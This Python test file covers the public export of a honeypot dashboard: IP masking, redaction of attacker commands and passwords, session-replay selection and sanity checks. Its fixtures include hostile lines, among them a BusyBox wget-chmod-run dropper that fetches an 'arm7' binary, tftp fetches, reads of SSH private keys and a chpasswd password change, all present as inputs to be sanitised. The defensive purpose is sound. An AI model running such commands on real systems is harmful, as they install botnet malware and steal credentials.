"""The public export: masking, timestamps, the session replay guards, and the
shape build() hands the page."""

import live_export


def test_mask_hides_the_host_octet():
    assert live_export.mask("203.0.113.45") == "203.0.113.x"
    assert live_export.mask("8.8.8.8") == "8.8.8.x"


def test_mask_keeps_only_the_provider_part_of_ipv6():
    assert live_export.mask("2001:db8:1234:5678::1") == "2001:db8:...."
    assert live_export.mask("2001:0db8::1") == "2001:db8:...."
    assert live_export.mask("::ffff:203.0.113.7") == "203.0.113.x"


def test_mask_drops_what_is_not_an_address():
    # One shared "unknown" merged every malformed value into a fake attacker.
    assert live_export.mask("not-an-address") == ""
    assert live_export.mask("unknown") == ""
    assert live_export.mask("1.2.3") == ""
    assert live_export.mask("") == ""


def test_public_command_shows_the_fake_shell_vocabulary():
    # The Telnet login dance and the BusyBox applets are the honeypot's own
    # words; showing their names is what the replay is for.
    assert live_export.public_command("enable") == "enable"
    assert live_export.public_command("system") == "system"
    assert live_export.public_command("shell") == "shell"
    assert live_export.public_command("cat /proc/mounts") == "cat /proc/mounts"
    assert live_export.public_command("find / -type f") == "find / -type f"


def test_public_command_reads_a_command_by_its_applet_name():
    # A bot that reaches an applet by path typed the same applet.
    assert (
        live_export.public_command("/bin/busybox wget http://198.51.100.9/x")
        == "busybox wget <url>"
    )
    assert live_export.public_command("/bin/sh") == "sh"
    assert live_export.public_command("./x") == "<program>"


def test_public_command_reads_a_whole_dropper_line():
    line = (
        "cd /tmp || cd /var/run; /bin/busybox wget http://198.51.100.9:81/bins/arm7 -O arm7; "
        "chmod 777 arm7; ./arm7 telnet"
    )
    assert live_export.public_command(line) == (
        "cd /tmp || cd /var/run; busybox wget <url> -O <file>; chmod 777 <file>; <program> <text>"
    )
    assert live_export.public_command("cat /proc/$pid/exe") == "cat /proc/<number>/exe"
    assert live_export.public_command("tftp -g 198.51.100.9") == "tftp -g <ip>"
    assert live_export.public_command("ls\ncd /mnt/") == "ls; cd /mnt"


def test_public_command_publishes_only_words_from_its_own_lists():
    # The rule itself, not examples of it: whatever is typed, every word that
    # comes out is one of ours or a placeholder.
    known = (
        live_export.PUBLIC_COMMANDS
        | live_export.PUBLIC_FLAGS
        | live_export.PUBLIC_WORDS
        | live_export.PUBLIC_PATHS
        | live_export.SHELL_WORDS
        | {"...", "/proc/<number>/exe", "[command", "withheld]"}
    )
    secret = "hunter2"
    lines = [
        f"echo {secret}",
        f"echo root:{secret}|chpasswd",
        f"PASS={secret} sh",
        f"sudo -p{secret} id",
        f"wget http://user:{secret}@198.51.100.9/{secret}",
        f"cat /home/{secret}/.ssh/id_rsa",
        f'sh -c "echo {secret}; id"',
        f"echo '{secret}",
        f'echo "{secret}',
        f"echo \\{secret}",
        f"echo ${{{secret}}}",
        f"echo $({secret})",
        f"echo `{secret}`",
        f"/tmp/{secret}/busybox {secret}",
        f"cat /proc/{secret}/exe",
        f"cat /tmp/../{secret}",
        f"-{secret}",
        f"ls>{secret}",
        f"echo <url>{secret}",
        f"{secret}\n{secret}\x00{secret}\u2028{secret}",
        f"cat <<{secret}",
        "busybox " + "A" * 5000 + secret,
        "' \" \\",
        "2001:db8::1 198.51.100.9",
    ]
    for line in lines:
        shown = live_export.public_command(line)
        assert secret not in shown, line
        assert "198.51" not in shown and "2001" not in shown, line
        for word in shown.replace(";", " ; ").split():
            assert word in known or live_export._PLACEHOLDER.fullmatch(word), (line, word)


def test_public_command_stays_quick_on_hostile_lines():
    import time

    started = time.monotonic()
    for line in ('"' * 60000, "\\" * 60000, "'\"" * 30000, "a" * 60000, "$(" * 30000, "/" * 60000):
        assert len(live_export.public_command(line)) < 400
    assert time.monotonic() - started < 1


def test_iso_timestamp_from_millis():
    # 1_700_000_000_000 ms is 2023-11-14T22:13:20Z.
    assert live_export.iso_timestamp(1_700_000_000_000) == "2023-11-14T22:13:20Z"
    # Whole seconds: the millis carry microseconds, the export does not.
    assert live_export.iso_timestamp(1_700_000_000_123) == "2023-11-14T22:13:20Z"
    assert live_export.iso_timestamp(None) == ""
    assert live_export.iso_timestamp("nope") == ""


def test_facet_normalises_to_a_list_of_strings():
    assert live_export.facet({"facet": ["FR", "France"]}) == ["FR", "France"]
    assert live_export.facet({"facet": "FR"}) == ["FR"]
    assert live_export.facet({"facet": None}) == []
    assert live_export.facet({}) == []


def _session_rows():
    return [
        {
            "command": "uname -a",
            "seq": 1,
            "since_prev_ms": 0,
            "src_ip": "203.0.113.5",
            "event_type": "ssh.command",
            "geo.country_iso": "FR",
            "timestamp": 1_700_000_000_000,
        },
        {
            "command": "cd /tmp; wget http://198.51.100.9/x",
            "seq": 2,
            "since_prev_ms": 1240,
            "geo.country_iso": "FR",
            "timestamp": 1_700_000_001_240,
        },
        {
            "command": "chmod +x x",
            "seq": 3,
            "since_prev_ms": 430,
            "geo.country_iso": "FR",
            "timestamp": 1_700_000_001_670,
        },
        {
            "command": "./x",
            "seq": 4,
            "since_prev_ms": 310,
            "geo.country_iso": "FR",
            "timestamp": 1_700_000_001_980,
        },
    ]


def _api():
    return {"account_id": 1, "api_key": "k", "region": "US"}


def test_collect_session_returns_commands_in_order(monkeypatch):
    monkeypatch.setattr(live_export, "run_nrql", lambda *a, **k: _session_rows())
    session = live_export.collect_session(_api(), "01JBQ3ABCDEF")
    assert session is not None
    assert session["country"] == "FR"
    assert [c["seq"] for c in session["commands"]] == [1, 2, 3, 4]
    assert session["commands"][0]["command"] == "uname -a"
    assert session["commands"][1]["command"] == "cd /tmp; wget <url>"
    assert session["commands"][3]["command"] == "<program>"


def test_collect_session_labels_the_service_and_masks_the_address(monkeypatch):
    # The picker labels a session with where it came from and which honeypot
    # it typed into, and the address on a public page is never the whole one.
    monkeypatch.setattr(live_export, "run_nrql", lambda *a, **k: _session_rows())
    session = live_export.collect_session(_api(), "01JBQ3ABCDEF")
    assert session["service"] == "ssh"
    assert session["ip"] == "203.0.113.x"


def test_collect_session_refuses_an_id_outside_the_alphabet():
    # The id is interpolated into NRQL, so a value that is not the id
    # generator's own shape is never let into the query.
    assert live_export.collect_session(_api(), "bad'; DROP TABLE") is None


def test_collect_session_refuses_a_session_of_under_four_commands(monkeypatch):
    monkeypatch.setattr(live_export, "run_nrql", lambda *a, **k: _session_rows()[:3])
    assert live_export.collect_session(_api(), "01JBQ3ABCDEF") is None


def test_collect_session_drops_blank_commands(monkeypatch):
    rows = [
        *_session_rows(),
        {
            "command": "   ",
            "seq": 5,
            "since_prev_ms": 10,
            "src_ip": "203.0.113.5",
            "event_type": "ssh.command",
            "geo.country_iso": "FR",
            "timestamp": 1_700_000_002_000,
        },
    ]
    monkeypatch.setattr(live_export, "run_nrql", lambda *a, **k: rows)
    session = live_export.collect_session(_api(), "01JBQ3ABCDEF")
    assert len(session["commands"]) == 4  # the blank one is gone


def test_collect_sessions_diversifies_by_country_and_service(monkeypatch):
    # Five copies of one AD/telnet script are not five replays: at most two
    # per (country, service) first, then the busiest of what is left, and
    # the list comes back in the order the attacks happened.
    import itertools

    counter = itertools.count()
    variants = [
        ("AD", "telnet", "enable", 4000),
        ("AD", "telnet", "system", 3000),
        ("AD", "telnet", "shell", 2000),
        ("AD", "telnet", "id", 1000),
        ("FR", "ssh", "uname -a", 5000),
        ("FR", "ssh", "ps", 0),
    ]

    def _rows_for(query, **_kwargs):
        country, service, first, offset = variants[next(counter) % len(variants)]
        rows = _session_rows()
        rows[0] = {
            **rows[0],
            "command": first,
            "geo.country_iso": country,
            "event_type": f"{service}.command",
            "timestamp": 1_700_000_000_000 + offset * 1000,
        }
        return rows

    monkeypatch.setattr(live_export, "run_nrql", _rows_for)
    results = {"top_sessions": [{"facet": f"01JBQ3ABCDE{i}", "commands": 54} for i in range(6)]}
    sessions = live_export.collect_sessions(_api(), results)
    assert len(sessions) == live_export.REPLAY_SESSIONS
    assert sum(1 for item in sessions if item["country"] == "FR") == 2
    assert sum(1 for item in sessions if item["country"] == "AD") == 3
    # The AD sessions picked are the three busiest; the fourth busiest,
    # "id", is the one left out.
    assert {item["commands"][0]["command"] for item in sessions if item["country"] == "AD"} == {
        "enable",
        "system",
        "shell",
    }
    started = [item["started_at"] for item in sessions]
    assert started == sorted(started)


def test_collect_sessions_returns_one_entry_per_busy_session(monkeypatch):
    # Each session gets its own first command, so the picker sees two
    # different attacks instead of one script twice.
    import itertools

    counter = itertools.count()
    first_commands = ["uname -a", "id"]

    def _rows_for(query, **_kwargs):
        rows = _session_rows()
        rows[0] = {**rows[0], "command": first_commands[next(counter) % 2]}
        return rows

    monkeypatch.setattr(live_export, "run_nrql", _rows_for)
    results = {
        "top_sessions": [
            {"facet": "01JBQ3ABCDEF", "commands": 9},
            {"facet": "01JBQ3GHJKMN", "commands": 7},
        ]
    }
    sessions = live_export.collect_sessions(_api(), results)
    assert len(sessions) == 2
    assert all(len(item["commands"]) == 4 for item in sessions)


def test_collect_sessions_skips_a_repeated_script(monkeypatch):
    # One bot running the same dropper script twice is one replay, not two.
    monkeypatch.setattr(live_export, "run_nrql", lambda *a, **k: _session_rows())
    results = {
        "top_sessions": [
            {"facet": "01JBQ3ABCDEF", "commands": 54},
            {"facet": "01JBQ3GHJKMN", "commands": 54},
        ]
    }
    assert len(live_export.collect_sessions(_api(), results)) == 1


def test_collect_sessions_skips_the_same_script_from_another_bot(monkeypatch):
    # The telnet script of 17 December 2026: three bots, different addresses,
    # each looping the same lines a different number of times.
    def _rows_for(query, **_kwargs):
        rows = _session_rows()
        if "'01JBQ3GHJKMN'" in query:
            rows = [{**row, "src_ip": "198.51.100.77"} for row in [*rows, *rows[:2]]]
            rows.reverse()
        return rows

    monkeypatch.setattr(live_export, "run_nrql", _rows_for)
    results = {
        "top_sessions": [
            {"facet": "01JBQ3ABCDEF", "commands": 54},
            {"facet": "01JBQ3GHJKMN", "commands": 60},
        ]
    }
    assert len(live_export.collect_sessions(_api(), results)) == 1


def test_collect_sessions_stops_at_the_first_short_session(monkeypatch):
    # The facet comes back ordered by count, so everything after a session
    # under the floor is shorter still.
    monkeypatch.setattr(live_export, "run_nrql", lambda *a, **k: _session_rows())
    results = {
        "top_sessions": [
            {"facet": "01JBQ3ABCDEF", "commands": 9},
            {"facet": "01JBQ3GHJKMN", "commands": 2},
            {"facet": "01JBQ3PQRSTV", "commands": 2},
        ]
    }
    assert len(live_export.collect_sessions(_api(), results)) == 1


def test_collect_sessions_caps_the_list(monkeypatch):
    # Eight distinct sessions, one per facet; the picker still stops at five.
    import itertools

    counter = itertools.count()
    first_commands = [
        "uname -a",
        "id",
        "ps",
        "ls",
        "pwd",
        "whoami",
        "hostname",
        "uptime",
    ]

    def _rows_for(query, **_kwargs):
        rows = _session_rows()
        rows[0] = {
            **rows[0],
            "command": first_commands[next(counter) % len(first_commands)],
        }
        return rows

    monkeypatch.setattr(live_export, "run_nrql", _rows_for)
    results = {"top_sessions": [{"facet": f"01JBQ3ABCDE{i}", "commands": 9} for i in range(8)]}
    sessions = live_export.collect_sessions(_api(), results)
    assert len(sessions) == live_export.REPLAY_SESSIONS


def test_collect_sessions_handles_no_session():
    assert live_export.collect_sessions(_api(), {"top_sessions": []}) == []


def _results_for_build():
    return {
        "totals": [{"events": 1380, "attackers": 15, "sessions": 334}],
        "captures": [{"samples": 0}],
        "countries": [{"facet": ["FR", "France"], "events": 718, "attackers": 1}],
        "countries_total": [{"total": 1}],
        "passwords": [
            {"facet": "123456", "tries": 40, "sources": 9},
            {"facet": "hunter2", "tries": 3, "sources": 1},
        ],
        "usernames": [{"facet": "root", "tries": 30}],
        "commands": [
            {"facet": ["uname -a", "T1082", "System Information Discovery"], "seen": 4},
            {"facet": ["ls", "None", "None"], "seen": 2},
        ],
        "pairs": [
            {"facet": ["root", "123456"], "tries": 31},
            {"facet": ["admin", "None"], "tries": 4},
        ],
        "techniques": [{"facet": ["T1105", "Ingress Tool Transfer"], "events": 9}],
        "classified": [{"classified": 900}],
        "recent": [
            {
                "timestamp": 1_700_000_000_000,
                "src_ip": "203.0.113.5",
                "geo.country_iso": "FR",
                "event_type": "ssh.command",
                "username": "",
                "password": "",
                "command": "id",
            }
        ],
        "daily": [{"beginTimeSeconds": 1_700_000_000, "count": 5}],
        "hourly": [
            {"beginTimeSeconds": 1_700_000_000, "count": 2},
            {"beginTimeSeconds": 1_700_003_600, "count": 3},
        ],
        "origins": [
            {
                "facet": ["Paris", "FR", "France"],
                "events": 718,
                "attackers": 1,
                "lat": 48.85,
                "lon": 2.35,
            }
        ],
        "located": [{"located": 756}],
        "first_event": [{"first": 1_699_000_000_000}],
        "classification": [
            {"facet": ["ssh", "bot"], "sessions": 120},
            {"facet": ["ssh", "human"], "sessions": 3},
            {"facet": ["telnet", "unknown"], "sessions": 41},
        ],
        "top_sessions": [],
    }


def test_build_generated_at_has_no_fractional_seconds():
    # The committed file still carries microseconds from before PR #18;
    # build() already strips them, and this pins that down.
    import re

    payload = live_export.build(_results_for_build(), None)
    assert re.fullmatch(r"\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}Z", payload["generated_at"])


def test_build_reports_unlocated_and_classified_events():
    # 1380 events, 756 located: 624 have no country at all. 900 carry a
    # MITRE technique; the rest are logins and session starts and ends.
    payload = live_export.build(_results_for_build(), None)
    assert payload["totals"]["unlocated_events"] == 624
    assert payload["totals"]["classified_events"] == 900


def test_build_merges_rows_that_read_identically_on_the_page():
    # Two uncommon usernames are one "[username withheld]" line, two
    # withheld passwords one "(withheld)" line, and pairs that differ only
    # behind a withheld label merge too; the sums do not change.
    results = _results_for_build()
    results["usernames"] = [
        {"facet": "alice", "tries": 10},
        {"facet": "bob", "tries": 7},
        {"facet": "root", "tries": 30},
    ]
    results["passwords"] = [
        {"facet": "123456", "tries": 40, "sources": 9},
        {"facet": "hunter2", "tries": 3, "sources": 1},
        {"facet": "hunter3", "tries": 5, "sources": 1},
    ]
    results["pairs"] = [
        {"facet": ["alice", "hunter2"], "tries": 6},
        {"facet": ["bob", "hunter2"], "tries": 4},
        {"facet": ["root", "123456"], "tries": 31},
    ]
    results["commands"] = [
        {"facet": ["./x", "None", "None"], "seen": 5},
        {"facet": ["./y", "None", "None"], "seen": 3},
        {"facet": ["uname -a", "T1082", "System Information Discovery"], "seen": 4},
        {"facet": ["uname -a", "None", "None"], "seen": 2},
    ]
    payload = live_export.build(results, None)
    assert payload["usernames"] == [
        {"label": "root", "value": 30},
        {"label": "[username withheld]", "value": 17},
    ]
    assert payload["passwords"] == [
        {"label": "123456", "value": 40},
        {"label": "(withheld)", "value": 8},
    ]
    assert payload["pairs"] == [
        {"username": "root", "password": "123456", "tries": 31},
        {
            "username": "[username withheld]",
            "password": "",
            "password_withheld": True,
            "tries": 10,
        },
    ]
    # The two technique-less "<program>" rows merge; the same
    # label with a technique, and without one, stay separate rows.
    assert payload["commands"] == [
        {"label": "<program>", "value": 8},
        {
            "label": "uname -a",
            "value": 4,
            "technique_id": "T1082",
            "technique": "System Information Discovery",
        },
        {"label": "uname -a", "value": 2},
    ]


def test_build_shapes_the_payload():
    payload = live_export.build(_results_for_build(), None)
    assert payload["totals"]["events"] == 1380
    assert payload["totals"]["countries"] == 1
    assert payload["totals"]["countries_total"] == 1
    assert payload["totals"]["countries_truncated"] is False
    assert payload["countries"][0]["iso2"] == "FR"
    # count(*) is events, and the field says so.
    assert payload["countries"][0]["events"] == 718
    assert "attacks" not in payload["countries"][0]
    assert payload["origins"][0]["events"] == 718
    assert payload["located_events"] == 756
    assert payload["collecting_since"] == "2023-11-03T08:26:40Z"
    assert payload["recent"][0]["ip"] == "203.0.113.x"  # masked
    assert payload["session"] is None
    assert payload["sessions"] == []


def test_build_flags_a_country_list_cut_by_the_facet_cap():
    # The countries query is LIMIT MAX and says nothing when it cuts, so the
    # total beside it is what tells the page the list is short.
    results = _results_for_build()
    results["countries_total"] = [{"total": 3}]
    payload = live_export.build(results, None)
    assert payload["totals"]["countries"] == 1
    assert payload["totals"]["countries_total"] == 3
    assert payload["totals"]["countries_truncated"] is True


def test_build_keeps_an_hourly_series_beside_the_daily_one():
    # A sensor two days old has twenty eight empty columns in a thirty day
    # chart, so the page needs something denser to draw while it is young.
    payload = live_export.build(_results_for_build(), None)
    assert [row["count"] for row in payload["hourly"]] == [2, 3]
    assert payload["hourly"][0]["at"] == "2023-11-14T22:13:20Z"


def test_build_carries_the_technique_the_sensor_mapped_each_command_to():
    # The grouping on the page is the sensor's own classification, not a
    # second set of rules in the browser.
    commands = live_export.build(_results_for_build(), None)["commands"]
    assert commands[0]["label"] == "uname -a"
    assert commands[0]["technique_id"] == "T1082"
    assert commands[0]["technique"] == "System Information Discovery"
    # A command no rule matched carries no technique rather than a "None".
    assert "technique_id" not in commands[1]


def test_build_pairs_a_username_with_the_password_sent_beside_it():
    pairs = live_export.build(_results_for_build(), None)["pairs"]
    assert pairs[0] == {"username": "root", "password": "123456", "tries": 31}
    # An empty password comes back as the facet "None" and is not a password.
    assert pairs[1] == {"username": "admin", "password": "", "tries": 4}


def test_build_shows_a_password_only_once_enough_sources_sent_it():
    payload = live_export.build(_results_for_build(), None)
    labels = {row["label"]: row["value"] for row in payload["passwords"]}
    assert labels["123456"] == 40  # nine addresses sent it: shown
    assert "hunter2" not in labels  # one address sent it: withheld
    assert labels["(withheld)"] == 3


def test_build_withholds_a_single_visitors_password_everywhere():
    results = _results_for_build()
    results["pairs"].append({"facet": ["admin", "hunter2"], "tries": 3})
    results["recent"][0]["password"] = "hunter2"
    payload = live_export.build(results, None)
    assert all(pair["password"] != "hunter2" for pair in payload["pairs"])
    # The username of that pair stays: it is the attempt, not the secret.
    assert {"username": "admin", "password": "", "password_withheld": True, "tries": 3} in payload[
        "pairs"
    ]
    assert payload["recent"][0]["password"] == ""


def test_build_withholds_every_password_when_the_source_count_is_missing():
    results = _results_for_build()
    for row in results["passwords"]:
        row.pop("sources")
    payload = live_export.build(results, None)
    assert all(row["label"] in ("(withheld)", "(empty)") for row in payload["passwords"])
    assert payload["pairs"][0]["password"] == ""


def test_build_masks_every_recent_address():
    payload = live_export.build(_results_for_build(), None)
    for event in payload["recent"]:
        assert event["ip"].endswith(".x") or ":...." in event["ip"] or event["ip"] == "unknown"


def test_build_withholds_private_values_even_if_repeated():
    results = _results_for_build()
    results["passwords"].append({"facet": "private-secret", "tries": 10, "sources": 8})
    results["recent"][0].update(
        username="private-user", password="private-secret", command="echo private-argument"
    )
    payload = live_export.build(results, None)
    assert payload["recent"][0]["username"] == "[username withheld]"
    assert payload["recent"][0]["password"] == ""
    assert payload["recent"][0]["command"] == "echo <text>"
    assert all(row["label"] != "private-secret" for row in payload["passwords"])


def test_sanity_accepts_a_healthy_snapshot():
    assert live_export.sanity_problems(live_export.build(_results_for_build(), None)) == []


def test_sanity_refuses_zero_events_even_after_a_zero_snapshot():
    # An all zero answer is what New Relic gives for a wrong sensor name or a
    # stopped shipper. The old guard compared with the previous snapshot and
    # let this through once the committed one was itself zero.
    empty = {name: [] for name in live_export.REQUIRED_RESULTS}
    problems = live_export.sanity_problems(live_export.build(empty, None))
    assert len(problems) == 1
    assert "zero events" in problems[0]


def test_sanity_refuses_a_partial_snapshot():
    results = _results_for_build()
    results["origins"] = []
    results["recent"] = []
    problems = live_export.sanity_problems(live_export.build(results, None))
    assert any("origins is empty" in problem for problem in problems)
    # Recent covers two days of auth attempts; attacks older than that,
    # or commands only, leave it legitimately empty.
    assert not any("recent" in problem for problem in problems)
    assert not any("countries" in problem for problem in problems)


def _run_main(monkeypatch, tmp_path, results, *extra):
    import sys

    output = tmp_path / "live.json"
    output.write_text('{"previous": true}\n', encoding="utf-8")
    monkeypatch.setattr(live_export, "settings_from_environment", dict)
    monkeypatch.setattr(
        live_export, "run_nrql", lambda query, **settings: results.get(_name_of(query), [])
    )
    monkeypatch.setattr(sys, "argv", ["live_export.py", "--output", str(output), *extra])
    return live_export.main(), output.read_text(encoding="utf-8")


def _name_of(query):
    # main() pins every relative window to fixed bounds, so the text is
    # compared without its time window.
    def stem(text):
        return text.split(" SINCE ")[0]

    for name, text in live_export.QUERIES.items():
        if stem(text) == stem(query):
            return name
    return ""


def test_pin_window_gives_every_query_the_same_end():
    now = 1_765_000_000_000
    pinned = live_export.pin_window("SELECT 1 FROM Log SINCE 30 days ago", now)
    # Calendar aligned: the 30 days ending today, the same window the
    # daily chart buckets, so the columns sum to the totals.
    day_start = now - now % 86_400_000
    assert pinned == f"SELECT 1 FROM Log SINCE {day_start - 29 * 86_400_000} UNTIL {now}"
    hourly = live_export.pin_window("TIMESERIES 1 hour SINCE 2 days ago", now)
    assert hourly.endswith(f"UNTIL {now}")
    for query in live_export.QUERIES.values():
        assert " ago" not in live_export.pin_window(query, now)


def test_recent_mixes_logins_and_commands():
    results = _results_for_build()
    results["recent_commands"] = [
        {
            "timestamp": 1_700_000_100_000,
            "src_ip": "203.0.113.9",
            "geo.country_iso": "FR",
            "event_type": "telnet.command",
            "username": "",
            "password": "",
            "command": "id",
        }
    ]
    payload = live_export.build(results, None)
    kinds = {row["kind"] for row in payload["recent"]}
    assert {"ssh.command", "telnet.command"} <= kinds


def test_main_leaves_the_published_file_alone_when_the_export_is_empty(
    monkeypatch, tmp_path, capsys
):
    status, content = _run_main(monkeypatch, tmp_path, {})
    assert status == 2
    assert content == '{"previous": true}\n'
    assert "refusing to publish" in capsys.readouterr().err


def test_main_publishes_an_empty_snapshot_only_when_told_to(monkeypatch, tmp_path):
    status, content = _run_main(monkeypatch, tmp_path, {}, "--allow-empty")
    assert status == 0
    assert '"events": 0' in content


def test_main_publishes_a_healthy_snapshot(monkeypatch, tmp_path):
    status, content = _run_main(monkeypatch, tmp_path, _results_for_build())
    assert status == 0
    assert '"events": 1380' in content


def test_the_sensor_location_is_checked_before_it_reaches_the_page():
    assert live_export.parse_location("-23.5558,-46.6396,São Paulo,Brazil") == {
        "lat": -23.5558,
        "lon": -46.6396,
        "city": "São Paulo",
        "country": "Brazil",
    }
    assert live_export.parse_location("1,2") == {"lat": 1.0, "lon": 2.0, "city": "", "country": ""}
    for bad in ("", "1", "91,0", "0,181", "nan,0", "0,inf", "1,2,<b>x</b>", "1,2,a,b,c", "x,y"):
        assert live_export.parse_location(bad) is None, bad


def test_the_payload_names_its_sensor():
    payload = live_export.build(
        {name: [] for name in live_export.QUERIES}, None, sensor_name="arapuca-au-sydney-1"
    )
    assert payload["sensor"] == "arapuca-au-sydney-1"


def _loop_rows(command, count=200):
    return [
        {
            "command": command,
            "seq": seq,
            "since_prev_ms": 0,
            "src_ip": "195.178.110.7",
            "event_type": "telnet.command",
            "geo.country_iso": "AD",
            "timestamp": 1_700_000_000_000 + seq,
        }
        for seq in range(1, count + 1)
    ]


def test_readable_lines_ignores_withheld_commands_and_repeats():
    session = {
        "commands": [
            {"command": "[command withheld]"},
            {"command": "<program> <text>"},
            {"command": "busybox wget <url>"},
            {"command": "busybox wget <url>"},
            {"command": "uname -a"},
        ]
    }
    assert live_export.readable_lines(session) == 2


def test_collect_sessions_drops_a_bot_looping_one_withheld_line(monkeypatch):
    # The picker of 17 December 2026: the busiest sessions were bots typing
    # one line 200 times, and the replay showed nothing readable.
    loops = {
        "01JBQ3AAAAAA": _loop_rows("/bin/busybox wget http://198.51.100.9/x"),
        "01JBQ3BBBBBB": _loop_rows("./payload"),
    }

    def _rows_for(query, **_kwargs):
        for session_id, rows in loops.items():
            if session_id in query:
                return rows
        return _session_rows()

    monkeypatch.setattr(live_export, "run_nrql", _rows_for)
    results = {
        "top_sessions": [
            {"facet": "01JBQ3AAAAAA", "commands": 200},
            {"facet": "01JBQ3BBBBBB", "commands": 200},
            {"facet": "01JBQ3CCCCCC", "commands": 4},
        ]
    }
    sessions = live_export.collect_sessions(_api(), results)
    assert len(sessions) == 1
    assert sessions[0]["commands"][0]["command"] == "uname -a"


def test_collect_sessions_offers_the_most_readable_first(monkeypatch):
    # Six busy sessions with three readable lines each and one quieter session
    # with five: the quieter one still makes the picker, because readable
    # comes before busy.
    rich = [*_session_rows(), *_session_rows()]
    rich[4] = {**rich[4], "command": "id"}
    rich[5] = {**rich[5], "command": "ps"}

    ids = [f"01JBQ3BVSY{index}" for index in range(6)]
    firsts = ["whoami", "hostname", "uptime", "pwd", "ls", "w"]

    def _rows_for(query, **_kwargs):
        if "'01JBQ3RRRRRR'" in query:
            return rich
        rows = _session_rows()
        for session_id, first in zip(ids, firsts, strict=True):
            if f"'{session_id}'" in query:
                # A different first command per session, so none is read as
                # a repeat of another; still three readable lines each.
                rows[0] = {**rows[0], "command": first}
        return rows

    monkeypatch.setattr(live_export, "run_nrql", _rows_for)
    results = {
        "top_sessions": [
            *({"facet": session_id, "commands": 100} for session_id in ids),
            {"facet": "01JBQ3RRRRRR", "commands": 8},
        ]
    }
    sessions = live_export.collect_sessions(_api(), results)
    assert len(sessions) == live_export.REPLAY_SESSIONS
    assert any(live_export.readable_lines(item) == 5 for item in sessions)


def test_build_hides_the_city_of_a_single_attacker_origin():
    payload = live_export.build(_results_for_build(), None)
    origin = payload["origins"][0]
    assert origin["attackers"] == 1
    assert origin["city"] == ""
    assert origin["lat"] is None and origin["lon"] is None
    assert origin["country"] == "France"


def test_build_recent_timestamps_carry_no_second():
    payload = live_export.build(_results_for_build(), None)
    assert payload["recent"][0]["at"].endswith(":00Z")


def test_build_does_not_publish_the_classification_breakdown():
    # The page does not render it; publishing it only tells an attacker
    # how often the classifier stays undecided.
    payload = live_export.build(_results_for_build(), None)
    assert "classification" not in payload
    assert "classification" not in live_export.QUERIES


def test_collecting_since_says_when_it_is_only_a_lower_bound():
    payload = live_export.build(_results_for_build(), None)
    assert payload["collecting_since_exact"] is False
    payload = live_export.build(_results_for_build(), None, collecting_since="2026-11-03T00:00:00Z")
    assert payload["collecting_since"] == "2026-11-03T00:00:00Z"
    assert payload["collecting_since_exact"] is True


def test_series_buckets_are_calendar_aligned_and_the_last_is_partial():
    from datetime import UTC, datetime

    now_ms = int(datetime(2026, 12, 18, 15, 30, tzinfo=UTC).timestamp() * 1000)
    pinned = live_export.pin_window(live_export.QUERIES["daily"], now_ms)
    assert "TIMESERIES 1 day" in pinned
    start = int(pinned.split("SINCE ")[1].split(" ")[0])
    assert start % 86_400_000 == 0
    results = _results_for_build()
    results["daily"] = [
        {"beginTimeSeconds": 1_766_102_400, "count": 5},  # 2025-12-19T00:00Z
        {"beginTimeSeconds": 1_766_188_800, "count": 7},  # 2025-12-20T00:00Z
    ]
    payload = live_export.build(results, None, now=datetime(2025, 12, 20, 6, 0, tzinfo=UTC))
    assert payload["daily"][0]["partial"] is False
    assert payload["daily"][-1]["partial"] is True


def test_build_merges_single_attacker_origins_by_country():
    results = _results_for_build()
    results["origins"] = [
        {
            "facet": ["Paris", "FR", "France"],
            "events": 10,
            "attackers": 1,
            "lat": 48.85,
            "lon": 2.35,
        },
        {"facet": ["Lyon", "FR", "France"], "events": 5, "attackers": 1, "lat": 45.76, "lon": 4.83},
        {
            "facet": ["Berlin", "DE", "Germany"],
            "events": 7,
            "attackers": 3,
            "lat": 52.52,
            "lon": 13.4,
        },
    ]
    payload = live_export.build(results, None)
    france = [origin for origin in payload["origins"] if origin["iso2"] == "FR"]
    assert len(france) == 1
    assert france[0]["events"] == 15
    # Per-city unique counts do not sum to a country unique count.
    assert france[0]["attackers"] is None
    assert france[0]["city"] == "" and france[0]["lat"] is None


def test_map_queries_count_attack_events_like_the_origins():
    for key in ("countries", "countries_total", "located"):
        assert "ssh.channel_denied" in live_export.QUERIES[key], key
        assert "decoy IS NOT NULL" in live_export.QUERIES[key], key
    assert "attack_events" in live_export.QUERIES["totals"]


def test_zero_attack_events_does_not_fall_back_to_all_events():
    results = _results_for_build()
    results["totals"] = [{"events": 50, "attack_events": 0, "attackers": 0, "sessions": 3}]
    results["located"] = [{"located": 0}]
    payload = live_export.build(results, None)
    assert payload["totals"]["attack_events"] == 0
    assert payload["totals"]["unlocated_events"] == 0


def test_sanity_accepts_a_visits_only_snapshot():
    results = _results_for_build()
    results["totals"] = [{"events": 50, "attack_events": 0, "attackers": 0, "sessions": 3}]
    results["located"] = [{"located": 0}]
    results["countries"] = []
    results["countries_total"] = [{"total": 0}]
    results["origins"] = []
    results["recent"] = []
    payload = live_export.build(results, None)
    assert live_export.sanity_problems(payload) == []


def test_sanity_refuses_an_inconsistent_partial_snapshot():
    results = _results_for_build()
    # Located events past the attack total cannot both be true.
    results["totals"] = [{"events": 100, "attack_events": 40, "attackers": 5, "sessions": 3}]
    results["located"] = [{"located": 90}]
    payload = live_export.build(results, None)
    assert live_export.sanity_problems(payload)
    # Attack events with no attacker at all.
    results["totals"] = [{"events": 100, "attack_events": 40, "attackers": 0, "sessions": 3}]
    results["located"] = [{"located": 40}]
    payload = live_export.build(results, None)
    assert live_export.sanity_problems(payload)


def test_countries_aggregate_by_iso2_not_by_name():
    results = _results_for_build()
    results["countries"] = [
        {"facet": ["FR", "France"], "events": 10, "attackers": 3},
        {"facet": ["FR", "French Republic"], "events": 5, "attackers": 2},
    ]
    results["countries_total"] = [{"total": 1}]
    payload = live_export.build(results, None)
    assert len(payload["countries"]) == 1
    assert payload["countries"][0]["events"] == 15
    assert payload["totals"]["countries"] == 1
    assert payload["totals"]["countries_truncated"] is False


def test_single_attacker_origins_do_not_sum_attackers():
    results = _results_for_build()
    results["origins"] = [
        {
            "facet": ["Paris", "FR", "France"],
            "events": 4,
            "attackers": 1,
            "lat": 48.85,
            "lon": 2.35,
        },
        {"facet": ["Lyon", "FR", "France"], "events": 3, "attackers": 1, "lat": 45.76, "lon": 4.83},
    ]
    payload = live_export.build(results, None)
    merged = [o for o in payload["origins"] if not o["city"]]
    assert len(merged) == 1
    assert merged[0]["events"] == 7
    # Per-city unique counts do not add up to a country unique count;
    # the merged row must not claim one.
